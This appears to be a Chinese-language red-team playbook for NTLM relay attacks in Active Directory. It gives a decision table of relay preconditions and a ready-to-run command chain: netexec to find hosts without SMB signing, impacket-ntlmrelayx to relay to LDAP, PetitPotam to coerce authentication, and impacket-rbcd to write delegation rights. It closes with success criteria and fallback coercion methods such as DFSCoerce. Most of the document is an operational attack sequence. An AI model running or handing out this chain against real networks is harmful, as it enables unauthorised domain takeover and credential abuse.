## 决策表

| 前提 | 触发 | 中继目标 |
| --- | --- | --- |
| SMB 签名未强制 | PetitPotam / PrinterBug / DFSCoerce | SMB 目标 / ADCS HTTP |
| LDAP 签名未强制 | 同上 | LDAP → RBCD / Shadow Credentials |
| ADCS Web 注册开放 | 强制认证 | `certsrv` 申请机器/用户证书 |
| MSSQL 未强制签名 | 强制认证 | MSSQL 执行 |
| 可建机器账户 | 无需触发 | RBCD 配置 |

判定顺序：先查签名 —— 签名强制就没有中继，别浪费时间。

## 最小可执行串

```bash
# 1. 找可中继目标（SMB 签名未强制）
netexec smb INTERNAL_CIDR --gen-relay-list relay_targets.txt

# 2. 起中继（SMB → LDAP，落 RBCD）
impacket-ntlmrelayx -t ldap://DC --delegate-access -smb2support

# 3. 触发目标机器认证
python PetitPotam.py RELAY_IP TARGET

# 4. 用拿到的机器账户配置 RBCD / 取票（转 rift-kerb）
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write DOMAIN/USER:PASSWORD -dc-ip DC
```

## 判据

- `hit`：中继端收到有效认证 + 目标接受了中继身份（返回成功），不是只看响应码
- LDAP 中继：成功写入 `msDS-AllowedToActOnBehalfOfOtherIdentity`，随后取票成功
- ADCS：拿到证书并能 `certipy auth` 取 TGT
- 假点：认证被转发但目标要求签名/EPA，返回 `STATUS_ACCESS_DENIED`
- 记录签名状态与 EPA 配置作为前提证据

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| SMB 签名强制 | 换 LDAP/HTTP 中继目标，或转 Kerberos 路径 |
| 强制认证不到 | 换协议：DFSCoerce / MSEven / WebDAV / EfsRpc |
| LDAP 需要签名 | 试 LDAPS/StartTLS 是否同样强制；换 ADCS HTTP |
| 中继成功但无权限 | 转 ACL / RBCD 写权限，记录可写对象 |
